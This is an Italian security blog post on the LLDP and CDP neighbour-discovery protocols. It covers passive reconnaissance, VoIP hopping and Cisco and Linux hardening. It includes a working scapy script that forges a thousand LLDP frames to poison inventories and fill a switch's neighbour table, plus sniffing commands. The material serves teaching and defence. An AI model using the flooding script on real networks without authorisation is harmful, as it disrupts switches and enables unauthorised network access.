---
title: "LLDP e CDP: i protocolli di discovery che raccontano la rete a chi ascolta"
description: "CDP e LLDP annunciano modello, versione software, VLAN e IP di management a ogni porta. Come si sfruttano per la ricognizione e il VoIP hopping, e come limitarli su switch Cisco e host Linux."
slug: "lldp-cdp-discovery-protocol-security"
date: 2026-12-14T09:00:00+02:00
lastmod: 2026-12-24T18:00:00+01:00
categories:
    - Security
    - Networking
tags:
    - Network Security
    - Attacks
    - Hardening
    - Linux
    - Packet Analysis
keywords:
    - LLDP
    - CDP
    - discovery
    - reconnaissance
    - VoIP hopping
    - CDPwn
image: "cover.png"
toc: true
math: true
links:
  - title: "lldpd — implementazione LLDP/CDP per Linux"
    description: Documentazione di lldpd e del client lldpcli usato negli esempi.
    website: https://lldpd.github.io/
  - title: "CVE-2020-3110 — vulnerabilità nel parser CDP (CDPwn)"
    description: Scheda NVD di una delle vulnerabilità di memory corruption nel parsing dei pacchetti CDP.
    website: https://nvd.nist.gov/vuln/detail/CVE-2020-3110
  - title: "Scapy — documentazione"
    description: Libreria usata per costruire frame LLDP (modulo scapy.contrib.lldp).
    website: https://scapy.readthedocs.io/en/latest/
---

## Perché conta

Ogni switch, telefono IP e access point moderno parla un protocollo di *neighbor discovery* a livello 2: **LLDP** (IEEE 802.1AB, standard) o **CDP** (Cisco, proprietario). Servono a costruire la topologia e a configurare i telefoni VoIP, ma i frame vengono emessi **in chiaro, senza autenticazione, su ogni porta**, comprese quelle d'accesso dove si collega un utente qualsiasi. Chi li cattura impara modello dell'apparato, versione del sistema operativo, hostname, indirizzo di management e VLAN: ricognizione gratuita, prima ancora di [uno scan di porte]({{< relref "post/port-scanning-nmap-detection" >}}). Chi li *forgia* può confondere gli inventari o, nel caso del VoIP, entrare in una VLAN a cui non dovrebbe avere accesso. E il parser stesso è superficie d'attacco: con **CDPwn** (2020) sono state trovate vulnerabilità di memory corruption nel parsing CDP, come [CVE-2020-3110](https://nvd.nist.gov/vuln/detail/CVE-2020-3110).

## Come funziona

LLDP usa Ethertype `0x88CC` e il multicast `01:80:C2:00:00:0E`, un indirizzo che i bridge conformi **non inoltrano**: il frame arriva solo al vicino diretto. CDP usa `01:00:0C:CC:CC:CC` con SNAP. Ogni frame è una sequenza di TLV (Type-Length-Value); i primi tre (Chassis ID, Port ID, TTL) sono obbligatori.

```mermaid
sequenceDiagram
    participant S as Switch (porta Gi0/5)
    participant H as Host collegato
    loop ogni 30 s
        S->>H: LLDPDU: ChassisID, PortID, TTL=120,<br/>SysName, SysDescr, MgmtIP, VLAN
    end
    H->>S: LLDPDU (opzionale): SysName, capabilities
    Note over S,H: nessuna autenticazione, nessuna cifratura,<br/>il vicino resta in tabella finché scade il TTL
```

Il TTL che il vicino annuncia è il prodotto dell'intervallo di trasmissione per il *hold multiplier*:

$$\text{TTL} = t_{tx} \cdot m = 30\ \text{s} \cdot 4 = 120\ \text{s}$$

Un apparato che riceve un frame con TTL $=0$ cancella subito il vicino dalla tabella: è il meccanismo di *shutdown* e anche uno strumento di disturbo se il frame è forgiato. Lo switch tiene una tabella di vicini di dimensione finita $N$: se un attaccante invia frame con $r$ Chassis ID distinti al secondo, la tabella si riempie in circa $T = N / r$ secondi (con $N = 1000$ e $r = 100$ al secondo, 10 s), e i vicini legittimi non trovano più posto o vengono scartati a seconda dell'implementazione.

## L'attacco

**Ricognizione passiva.** Basta mettere la scheda in ascolto e attendere un intervallo (30 s per LLDP, 60 s per CDP di default):

```bash
sudo tcpdump -nn -v -i eth0 'ether proto 0x88cc or ether dst 01:00:0c:cc:cc:cc'
# oppure, con lldpd installato:
sudo lldpcli show neighbors details
```

L'output contiene `SysDescr` (es. versione IOS), `MgmtIP` e la porta fisica: tutto ciò che serve per cercare le CVE note di quella release.

**Frame forgiato con scapy** per simulare un vicino (inventario avvelenato, saturazione della tabella):

```python
from scapy.all import Ether, sendp
from scapy.contrib.lldp import (LLDPDUChassisID, LLDPDUPortID, LLDPDUTimeToLive,
                                 LLDPDUSystemName, LLDPDUEndOfLLDPDU)
import random

def frame(i):
    mac = "02:00:00:%02x:%02x:%02x" % (i >> 16 & 255, i >> 8 & 255, i & 255)
    return (Ether(dst="01:80:c2:00:00:0e", src=mac, type=0x88cc) /
            LLDPDUChassisID(subtype=4, id=mac) /
            LLDPDUPortID(subtype=5, id="Gi0/1") /
            LLDPDUTimeToLive(ttl=120) /
            LLDPDUSystemName(system_name="core-sw-%d" % i) /
            LLDPDUEndOfLLDPDU())

sendp([frame(i) for i in range(1000)], iface="eth0", inter=0.01)
```

**VoIP hopping.** Gli switch con *LLDP-MED* o CDP assegnano la voice VLAN al dispositivo che si presenta come telefono. Un host che imita un telefono (strumenti come `voiphopper`, o un daemon LLDP configurato con le capability MED) ottiene la voice VLAN e quindi un secondo segmento raggiungibile, spesso meno filtrato. È l'equivalente "per presentazione" del [VLAN hopping]({{< relref "post/vlan-hopping-and-switch-hardening" >}}).

## La difesa

Il principio è lo stesso del [kernel hardening]({{< relref "post/kernel-hardening-sysctl" >}}): disattivare ciò che non serve, dove non serve. Sulle porte d'accesso verso utenti non c'è motivo di emettere LLDP/CDP; sulle porte verso telefoni sì, ma limitato.

**Switch Cisco IOS:** CDP spento del tutto; LLDP acceso, ma muto sulle porte utente.

```text {hl_lines=[1,6,7]}
no cdp run
lldp run
!
interface range GigabitEthernet1/0/1 - 40
 description ACCESS-UTENTI
 no lldp transmit
 no lldp receive
!
interface GigabitEthernet1/0/48
 description UPLINK-TO-CORE
 lldp transmit
 lldp receive
```

(Con `no lldp run` LLDP si spegne ovunque, uplink compresi: i comandi per porta non bastano a riaccenderlo. Se ci sono telefoni, lasciate `lldp transmit` e `lldp receive` anche sulle porte voce; verificate con `show lldp neighbors` e `show cdp neighbors`.)

**Host Linux:** non annunciare più del necessario e non fidarsi dei frame ricevuti.

```bash {hl_lines=[2,3]}
# /etc/lldpd.d/hardening.conf
configure system description "host"
configure lldp status rx-only
```

`rx-only` fa sì che l'host ascolti ma non annunci. Se l'host non ha bisogno di LLDP, `systemctl disable --now lldpd`. Per CDP, `lldpd` lo gestisce con `-c`: evitatelo sulle macchine che non sono apparati di rete.

**Rilevazione.** Un frame LLDP su una porta utente dove non dovrebbe esserci un apparato è un segnale: lo si può contare con Zeek o con un semplice filtro sul mirror (vedi [TAP e SPAN]({{< relref "post/network-tap-span-mirroring" >}})) e inviare al [SIEM]({{< relref "post/siem-log-correlation" >}}). Infine, tenete patchato il firmware: CDPwn colpiva il parser, non la configurazione.

## Lab

Con due namespace collegati da una coppia `veth` (o due nodi containerlab), installare `lldpd` su entrambi.

1. Mostrare quali informazioni lo switch/host A rivela a B con `lldpcli show neighbors details`.
2. Impostare su A `lldpcli configure lldp status rx-only` e verificare cosa vede B.
3. Spiegare perché un bridge Linux normale non propaga i frame LLDP tra due porte e come si cambierebbe.

{{< rawhtml >}}
<details><summary>Soluzione</summary>
<p>1. B vede chassis ID, port ID, <code>SysName</code>, <code>SysDescr</code> (con versione kernel) e gli indirizzi di management: tutto in chiaro, senza credenziali.</p>
<p>2. Con <code>rx-only</code> A smette di emettere LLDPDU: dopo <code>TTL</code> secondi (120 di default) B rimuove A dalla tabella dei vicini; con <code>lldpcli show neighbors</code> la voce scompare.</p>
<p>3. <code>01:80:C2:00:00:0E</code> appartiene al range riservato <code>01:80:C2:00:00:0X</code>, che i bridge 802.1D non inoltrano. Su Linux si può cambiare con il bitmask <code>group_fwd_mask</code> del bridge (es. <code>echo 0x4000 &gt; /sys/class/net/br0/bridge/group_fwd_mask</code>), ma è sconsigliato: propagare LLDP rende invisibile la reale topologia e allarga chi può vedere chi.</p>
</details>
{{< /rawhtml >}}

## Conclusione

LLDP e CDP non sono vulnerabilità: sono funzionalità pensate per una rete fidata. Il rischio nasce quando restano attive dove la rete fidata finisce. Regola pratica: **spenti sulle porte utente, ristretti sui telefoni, attivi solo sugli uplink** e sempre aggiornati. Si abbina bene a [DHCP snooping e DAI]({{< relref "post/dhcp-snooping-dynamic-arp-inspection" >}}) e [STP Guard]({{< relref "post/stp-attacks-bpdu-guard" >}}) per blindare il bordo di livello 2.

**Prossimo nella serie:** [Torna alla roadmap]({{< relref "post/network-security-roadmap" >}})
